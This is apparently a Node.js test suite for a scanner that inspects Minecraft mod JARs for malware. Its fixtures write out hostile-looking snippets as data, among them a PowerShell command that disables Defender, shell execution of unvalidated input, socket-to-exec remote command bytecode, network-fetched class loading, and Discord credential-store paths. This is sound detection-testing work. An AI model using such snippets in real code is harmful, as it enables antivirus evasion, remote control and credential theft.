const { test }=require('node:test');
const assert=require('node:assert/strict');
const {analyze,urlRisk,classifyShellArgv}=require('./scanner-harness.cjs')();
function jar(items) {
  const locals = [], central = [];
  let offset = 0;
  for (const [filename, data] of items) {
    const name = Buffer.from(filename), l = Buffer.alloc(30), c = Buffer.alloc(46);
    l.writeUInt32LE(0x04034b50); c.writeUInt32LE(0x02014b50);
    for (const n of [18,22]) l.writeUInt32LE(data.length,n);
    for (const n of [20,24]) c.writeUInt32LE(data.length,n);
    l.writeUInt16LE(name.length,26); c.writeUInt16LE(name.length,28);
    c.writeUInt32LE(offset,42); offset += l.length+name.length+data.length;
    locals.push(l,name,data); central.push(c,name);
  }
  const end = Buffer.alloc(22); end.writeUInt32LE(0x06054b50);
  end.writeUInt16LE(items.length,8); end.writeUInt16LE(items.length,10);
  end.writeUInt32LE(central.reduce((s,b)=>s+b.length,0),12); end.writeUInt32LE(offset,16);
  return Buffer.concat([...locals,...central,end]);
}

const scan=(name,source)=>analyze(new File([jar([['fabric.mod.json',Buffer.from('{"schemaVersion":1,"id":"evidence-test","version":"1"}')],[name,Buffer.from(source)]])],'fixture.jar'),()=>{});
const hit=(r,id)=>r.findings.find(x=>x.rule.id===id);
test('mine-looking substrings and passive assets do not establish mining', async()=>{
 for(const [name,s] of [['src/Model.java','class Model { String s="RandomXOR addNetherMineables"; }'],['assets/example/example.bbmodel','{"name":"RandomX","elements":[]}'],['mappings/mapping.tiny','tiny 2 0 official named\nc\ta\taddNetherMineables']]){
  assert.ok(!hit(await scan(name,s),'miner-pool'),name);
 }
 assert.ok(hit(await scan('config/miner.json','{"pools":[{"url":"stratum+tcp://pool.invalid:3333"}],"algo":"rx"}'),'miner-pool'));
 assert.ok(hit(await scan('src/Mode.java','class Mode { String command="xmrig.exe"; }'),'miner-pool'));
});
test('Java AI memory owner is not a reflective Windows loader', async()=>{
 const r=await scan('src/Memory.java','import net.minecraft.world.entity.ai.memory.MemoryModuleType; class Memory { Object f = MemoryModuleType.ATTACK_TARGET; }');
 assert.ok(!hit(r,'dll-reflective'));
 const native=await scan('src/Loader.c','extern int LdrLoadDll(void); int example(void) { return LdrLoadDll(); }');
 assert.ok(hit(native,'dll-reflective'));
});
test('only fully known local shell jobs qualify for reduced severity',async()=>{
 assert.equal(classifyShellArgv(['cmd.exe','/d','/c','ver']),'system-version');
 assert.equal(classifyShellArgv(['powershell.exe','-NoProfile','-Command','Get-CimInstance Win32_OperatingSystem']),'system-diagnostics');
 assert.equal(classifyShellArgv(['cmd.exe','/c','custom-unknown-job']),null);
 const safe=await scan('src/Read.java','class Read { void f() throws Exception { Runtime.getRuntime().exec("cmd.exe /d /c ver"); } }');
 const risky=await scan('src/Write.java','class Write { void f(String job) throws Exception { Runtime.getRuntime().exec("cmd.exe /c " + job); } }');
 assert.ok(!hit(safe,'exec-powershell'));assert.equal(hit(risky,'exec-powershell').rule.tier,'red');
 const mixed=await scan('src/Mix.java','class Mix { void f(String job) throws Exception { Runtime.getRuntime().exec("cmd.exe /c ver"); Runtime.getRuntime().exec("cmd.exe /c " + job); } }');
 assert.equal(hit(mixed,'exec-powershell').rule.tier,'red');
});
test('paste providers alone are not a C2 or executable finding',async()=>{
 assert.equal(urlRisk('https://pastebin.com/raw/test').t,'info');
 const r=await scan('src/Help.java','class Help { String u="https://pastebin.com/raw/test"; String direct="https://example.invalid/test.exe"; }');
 assert.ok(!hit(r,'c2-pastedrop'));
 assert.ok(hit(r,'h-sus-url'));
 assert.ok(hit(r,'h-sus-url').hits.every(x=>!x.v.includes('pastebin')));
});
test('complete family labels still match after identifier-boundary checks',async()=>{
 const r=await scan('src/Marker.java','class Marker { String a="NotSilentNetClient"; String b="X_STRRAT_Code"; String c="PréSilentNet"; }');
 assert.ok(!hit(r,'fam-sn-name')&&!hit(r,'fam-strrat'));
 const exact=await scan('src/Marker.java','class Marker { String a="SilentNet.exe"; String b="STRRAT"; }');
 assert.ok(hit(exact,'fam-sn-name')&&hit(exact,'fam-strrat'));
});
test('a safe-looking fragment in a comment does not clear unknown shell evidence',async()=>{
 const r=await scan('src/Marker.java','class Marker { void f(String job) throws Exception { Runtime.getRuntime().exec("cmd.exe /c " + job); // Runtime.getRuntime().exec("cmd.exe /c ver");\n} }');
 assert.equal(hit(r,'exec-powershell').rule.tier,'red');
 assert.equal(classifyShellArgv(['sh','-c','uname -a']),'system-diagnostics');
 assert.equal(classifyShellArgv(['cmd.exe','/c','ver && unknown']),null);
});
test('numeric tables and paths named pool are not cryptocurrency settings',async()=>{
 const r=await scan('config/settings.json','{"url":"https://example.invalid/lootPool","glyphs":"4'+'1'.repeat(94)+'"}');
 assert.ok(!hit(r,'miner-wallet-cfg'));
 const m=await scan('config/miner.json','{"pools":[{"url":"stratum+tls://pool.invalid:4000"}],"algo":"rx"}');
 assert.ok(hit(m,'miner-wallet-cfg')&&hit(m,'miner-pool'));
});
test('full malware labels inside passive locale values and raw model bytes do not identify a family',async()=>{
 const locale=await scan('assets/example/lang/ro_ro.json','{"entity.example.undead":"Strigoi","item.example.name":"Adwind"}');
 assert.ok(!hit(locale,'fam-strrat')&&!hit(locale,'fam-full-adwind'));
 const model=await scan('assets/example/models/figure.bmd',Buffer.concat([Buffer.from([0xfd,0,0xbe,0x01]),Buffer.from(' JRAT '),Buffer.from([0,0,0xff,0xfe,0])]));
 assert.ok(!hit(model,'fam-full-adwind'));
 const code=await scan('src/FamilyLabel.java','class FamilyLabel { String a="jRAT"; String b="STRRAT"; }');
 assert.ok(hit(code,'fam-full-adwind')&&hit(code,'fam-strrat'));
 const metadata=await scan('config/settings.json','{"name":"STRRAT","subject":"fixture"}');
 assert.ok(hit(metadata,'fam-strrat'));
});

test('validated compression is not encryption, but decoded indicators remain visible',async()=>{
 const {gzipSync}=require('node:zlib'), {randomBytes}=require('node:crypto');
 const corpus=Buffer.from(randomBytes(8192).toString('hex'));
 const clean=await scan('assets/payload.dat',gzipSync(corpus));
 assert.ok(!hit(clean,'h-packed'));
 const opaque=await scan('assets/payload.gz',randomBytes(8192));
 assert.ok(hit(opaque,'h-packed'));
 const protectedContent=await scan('assets/transport.gz',gzipSync(randomBytes(8192)));
 assert.ok(hit(protectedContent,'h-packed'));
 const dec=await scan('assets/config.json.gz',gzipSync('{"store":"Discord/Local Storage/leveldb"}'));
 assert.equal(hit(dec,'cred-discord')?.rule.tier,'red');
});

test('names are not Windows calls or Discord storage, even in repetitive library strings',async()=>{
 const java=await scan('src/Names.java','class Names { void VirtualProtect(){} void f(){VirtualProtect();} String s="kernel32"; String other="discordcanary"; }');
 assert.ok(!hit(java,'fileless-mem')&&!hit(java,'cred-discord'));
 const font=await scan('assets/font.otf','glyphglyphglyphglyphglyphZ.abcdef.abcdefghijklmnopqrstuvwxyzA');
 assert.ok(!hit(font,'cred-discord-ldb'));
 const data=await scan('config/data.json','{"dir":"%APPDATA%/DiscordCanary/Local Storage/leveldb"}');
 assert.equal(hit(data,'cred-discord')?.rule.tier,'red');
});

test('DLL search configuration alone is Review; a system-directory copy stays red',async()=>{
 const search=await scan('src/Loader.c','void init() { AddDllDirectory(appPrivateDirectory); }');
 assert.equal(hit(search,'dll-hijack')?.rule.tier,'amber');
 const copy=await scan('src/Loader.c',String.raw`void init() { CopyFileW(L"library.dll", L"C:\\Windows\\System32\\library.dll", 0); }`);
 assert.equal(hit(copy,'dll-hijack')?.rule.tier,'red');
});

test('a bare Minecraft credential reference is Review; unrelated concealment remains flagged',async()=>{
 const local=await scan('config/accounts.json','{"location":"launcher_accounts.json"}');
 assert.equal(hit(local,'cred-mc-token')?.rule.tier,'amber');
 const protectedMod=await analyze(new File([jar([
 ['fabric.mod.json',Buffer.from('{"schemaVersion":1,"id":"test","version":"1"}')],
 ['config/accounts.json',Buffer.from('{"location":"launcher_accounts.json"}')],
 ['data/opaque.bin',require('node:crypto').randomBytes(8192)]
 ])],'fixture.jar'),()=>{});
 assert.equal(hit(protectedMod,'cred-mc-token')?.rule.tier,'orange');
});

test('explicit ZIP encryption is flagged and the entry remains incomplete', async()=>{
 const z=jar([['data/payload.bin',Buffer.alloc(8192)]]);
 z.writeUInt16LE(1,6);
 z.writeUInt16LE(1,z.indexOf(Buffer.from('504b0102','hex'))+8);
 const r=await analyze(new File([z],'fixture.jar'),()=>{});
 assert.ok(hit(r,'h-packed').hits.some(x=>x.v.includes('encryption')));
 assert.ok(r.verdict.incomplete);
});

test('legitimate bytecode generation is not a loader; mixed fetch/define code remains red',async()=>{
 const clean=await scan('src/Local.java','import org.objectweb.asm.ClassWriter; class Local { Object f() { byte[] b=writer.toByteArray(); return defineClass(b).newInstance(); } }');
 assert.ok(!hit(clean,'fileless-mem'));
 const mixed=await scan('src/Mixed.java','import org.objectweb.asm.ClassWriter; class Mixed { Object f() { byte[] b = new java.net.URL("https://example.invalid/code").openConnection().getInputStream().readAllBytes(); return defineClass(b).newInstance(); } }');
 assert.equal(hit(mixed,'fileless-mem')?.rule.tier,'red');
});

test('credential and antivirus evidence distinguishes executable calls from identifiers',async()=>{
 const a=await scan('assets/fixture/lang/xx_yy.json','{"block.sandpaper":"SANDPAPIR","ui.verb":"ExclusionPath"}');
 assert.ok(!hit(a,'bc-dpapi')&&!hit(a,'exec-defender'));
 const b=await scan('sample.ps1','Set-MpPreference -DisableRealtimeMonitoring $true');
 assert.equal(hit(b,'exec-defender').rule.tier,'red');
 const c=await scan('src/Store.java','import com.sun.jna.platform.win32.Crypt32Util; class Store { byte[] load(byte[] b) { return Crypt32Util.cryptUnprotectData(b); } }');
 assert.equal(hit(c,'bc-dpapi').rule.tier,'amber');
 const d=await scan('src/Store.java','import com.sun.jna.platform.win32.Crypt32Util; class Store { String f = "Login Data"; byte[] load(byte[] b) { return Crypt32Util.cryptUnprotectData(b); } }');
 assert.equal(hit(d,'bc-dpapi').rule.tier,'red');
});
test('argument grammar recognizes only fixed, bounded read-only directory queries',()=>{
 assert.equal(classifyShellArgv(['CMD.EXE','/D','/C','DIR /-C C:\\']), 'directory-list');
 assert.equal(classifyShellArgv(['CMD.EXE','/D','/C','DIR C:\\ & unknown']), null);
 assert.equal(classifyShellArgv(['CMD.EXE','/D','/C','DIR \\server\\share']), null);
});
test('unlinked review flags do not become a red verdict just by accumulating',()=>{
 const {score}=require('./scanner-harness.cjs')();
 const rule=(id,tier,extra={})=>({rule:{id,tier,cat:['find'],...extra},hits:[{s:id+'.class'}]});
 const passive=[rule('cred-mc-token','amber',{inert:true}),rule('h-drop-run','amber',{inert:true}),rule('exfil-stage','amber'),rule('h-opaque','amber')];
 assert.notEqual(score(passive,[],false).level,'red');
 assert.equal(score([...passive,rule('exec-defender','red')],[],false).level,'red');
});

test('diagnostic VM text versus environment checks with process termination',async()=>{
 const a=await scan('example/Probe.java','class Probe { void f() { String n=System.getProperty("os.name"); System.out.println("VMware"); } }');
 assert.equal(hit(a,'anti-vm-props').rule.tier,'amber');
 const b=await scan('example/Probe.java','class Probe { void f() { if(System.getProperty("os.name").contains("VMware")) System.exit(0); } }');
 assert.equal(hit(b,'anti-vm-props').rule.tier,'red');
});
test('supported library alias is only Review, but misleading passive extensions stay red',async()=>{
 const b=Buffer.alloc(512); b.writeUInt16LE(0x5a4d,0); b.writeUInt32LE(64,60);
 b.writeUInt32LE(0x4550,64); b.writeUInt16LE(0x8664,68); b.writeUInt16LE(1,70);
 b.writeUInt16LE(0xf0,84); b.writeUInt16LE(0x2002,86); b.writeUInt16LE(0x20b,88);
 const a=await scan('bin/libfixture.so',b);
 assert.equal(hit(a,'h-ext-mismatch').rule.tier,'amber'); assert.ok(hit(a,'h-bundled-native-library'));
 const c=await scan('assets/fixture.png',b);
 assert.equal(hit(c,'h-ext-mismatch').rule.tier,'red');
});

test('VM diagnostic label is not the same as a guarded shutdown',async()=>{
 const diag=await scan('Probe.java','class Probe { void f(){ System.out.println("VMware"); } }');
 const guard=await scan('Probe.java','class Probe { void f(){ if (System.getProperty("os.name").contains("VMware")) System.exit(1); } }');
 assert.notEqual(hit(diag,'sus-antivm')?.rule.tier,'red');
 assert.equal(hit(guard,'sus-antivm')?.rule.tier,'red');
});
test('display and fetch-only binary links remain Review without a linked execution sink',async()=>{
 const url='https://fixture.invalid/sample.dll';
 const diag=await scan('Probe.java','class Probe { void f(){ System.out.println("'+url+'"); } }');
 assert.equal(hit(diag,'h-sus-url')?.rule.tier,'amber');
 const exec=await scan('Probe.java','class Probe { void f() throws Exception { java.net.URL u=new java.net.URL("'+url+'"); u.openStream(); } }');
 assert.equal(hit(exec,'h-sus-url')?.rule.tier,'amber');
});
test('an adjacent independently flagged behavior must not cause a RAT verdict',async()=>{
 const r=await scan('Probe.java','class Probe { String marker="Socket getInputStream ProcessBuilder"; }');
 assert.equal(r.rat?.rat,false);
 assert.notEqual(r.verdict.level,'red');
 assert.ok(hit(r,'h-remote-command-review'));
});

// Inert instruction records: the fixtures are never loaded or run by a JVM.
function instructionFixture(build){
 const pool=[null],add=z=>(pool.push(z),pool.length-1),u=s=>add({t:1,s}),cls=s=>add({t:7,i0:u(s)});
 const ref=(owner,name,desc,t=10)=>add({t,i0:cls(owner),i1:add({t:12,i0:u(name),i1:u(desc)})});
 const lit=s=>add({t:8,i0:u(s)});
 const code=build(ref,lit,cls).map(([name,...args],pc)=>({name,args,pc}));
 return {pool,methods:[{name:'fixture',desc:'(Ljava/lang/Object;)V',access:8,__ins:code}]};
}
test('compiled fixed shell arguments survive a local assignment; unknown and mixed arguments stay flagged',()=>{
 const {compiledShellProof}=require('./scanner-harness.cjs')();
 const fixture=(other=false,branch=false)=>instructionFixture((r,l)=>[
  ['ldc',l('cmd.exe /d /c ver')],['astore_1'],
  ...(branch?[['goto',2]]:[]),['invokestatic',r('java/lang/Runtime','getRuntime','()Ljava/lang/Runtime;')],
  ['aload_1'],['invokevirtual',r('java/lang/Runtime','exec','(Ljava/lang/String;)Ljava/lang/Process;')],['pop'],
  ...(other?[['invokestatic',r('java/lang/Runtime','getRuntime','()Ljava/lang/Runtime;')],['aload_0'],
    ['invokevirtual',r('java/lang/Runtime','exec','(Ljava/lang/String;)Ljava/lang/Process;')],['pop']]:[]),['return']]);
 assert.equal(compiledShellProof(fixture()),true);
 assert.equal(compiledShellProof(fixture(true)),false);
 assert.equal(compiledShellProof(fixture(false,true)),false);
});
test('remote command detection requires the tracked input at the execution operand',()=>{
 const {remoteOperandProof}=require('./scanner-harness.cjs')();
 const fixture=local=>instructionFixture((r,l,c)=>[
  ['new',c('java/io/DataInputStream')],['dup'],['aload_0'],
  ['invokevirtual',r('java/net/Socket','getInputStream','()Ljava/io/InputStream;')],
  ['invokespecial',r('java/io/DataInputStream','<init>','(Ljava/io/InputStream;)V')],
  ['invokevirtual',r('java/io/DataInputStream','readUTF','()Ljava/lang/String;')],['astore_1'],
  ['invokestatic',r('java/lang/Runtime','getRuntime','()Ljava/lang/Runtime;')],
  local?['ldc',l('fixture-literal')]:['aload_1'],
  ['invokevirtual',r('java/lang/Runtime','exec','(Ljava/lang/String;)Ljava/lang/Process;')],['pop'],['return']]);
 assert.equal(remoteOperandProof(fixture(false)),true);
 assert.equal(remoteOperandProof(fixture(true)),false);
});

test('guard that only adds diagnostics is distinguished from a guarded action',()=>{
 const {diagnosticGuardProof}=require('./scanner-harness.cjs')();
 const fixture=(suspicious=false)=>instructionFixture((r,l,c,f)=>[
  ['invokestatic',r('demo/Probe','isDebuggerConnected','()Z')],
  ['ifeq',4],
  ['getstatic',r('java/lang/System','out','Ljava/io/PrintStream;',9)],
  ['ldc',l('fixture diagnostic')],
  ['invokevirtual',suspicious?r('demo/Probe','unknown','(Ljava/lang/String;)V'):r('java/io/PrintStream','println','(Ljava/lang/String;)V')],
  ['return']]);
 assert.equal(diagnosticGuardProof(fixture(),'isDebuggerConnected'),true);
 assert.equal(diagnosticGuardProof(fixture(true),'isDebuggerConnected'),false);
});
test('all statically bound shell wrapper callers must prove fixed arguments',()=>{
 const {compiledShellProof}=require('./scanner-harness.cjs')();
 const fixture=mixed=>{
  const f=instructionFixture((r,l)=>[
   ['ldc',l('cmd /d /c ver')],['invokestatic',r('demo/Probe','run','(Ljava/lang/String;)Ljava/lang/Process;')],['pop'],
   ...(mixed?[['aload_0'],['invokestatic',r('demo/Probe','run','(Ljava/lang/String;)Ljava/lang/Process;')],['pop']]:[]),['return'],
   ['invokestatic',r('java/lang/Runtime','getRuntime','()Ljava/lang/Runtime;')],['aload_0'],
   ['invokevirtual',r('java/lang/Runtime','exec','(Ljava/lang/String;)Ljava/lang/Process;')],['areturn']]);
  const code=f.methods[0].__ins, j=code.findIndex(x=>x.name==='return')+1;
  f.methods[0].__ins=code.slice(0,j);f.thisClass='demo/Probe';
  f.methods.push({access:10,name:'run',desc:'(Ljava/lang/String;)Ljava/lang/Process;',exceptions:[],__ins:code.slice(j)});
  return f;
 };
 assert.equal(compiledShellProof(fixture(false)),true);
 assert.equal(compiledShellProof(fixture(true)),false);
 assert.equal(compiledShellProof({...fixture(false),nestedAccess:true}),false);
});

test('local class skeleton bytes are proven only for the exact loader operand',()=>{
 const {localClassBytesProof}=require('./scanner-harness.cjs')();
 const fixture=external=>instructionFixture((r,l,c)=>[
  ['new',c('org/objectweb/asm/ClassWriter')],['dup'],['iconst_0'],
  ['invokespecial',r('org/objectweb/asm/ClassWriter','<init>','(I)V')],['astore_1'],
  ['invokestatic',r('java/lang/invoke/MethodHandles','lookup','()Ljava/lang/invoke/MethodHandles$Lookup;')],
  ...(external?[['aload_0']]:[['aload_1'],['invokevirtual',r('org/objectweb/asm/ClassWriter','toByteArray','()[B')]]),
  ['invokevirtual',r('java/lang/invoke/MethodHandles$Lookup','defineClass','([B)Ljava/lang/Class;')],['pop'],['return']]);
 assert.equal(localClassBytesProof(fixture(false)),true);
 assert.equal(localClassBytesProof(fixture(true)),false);
});
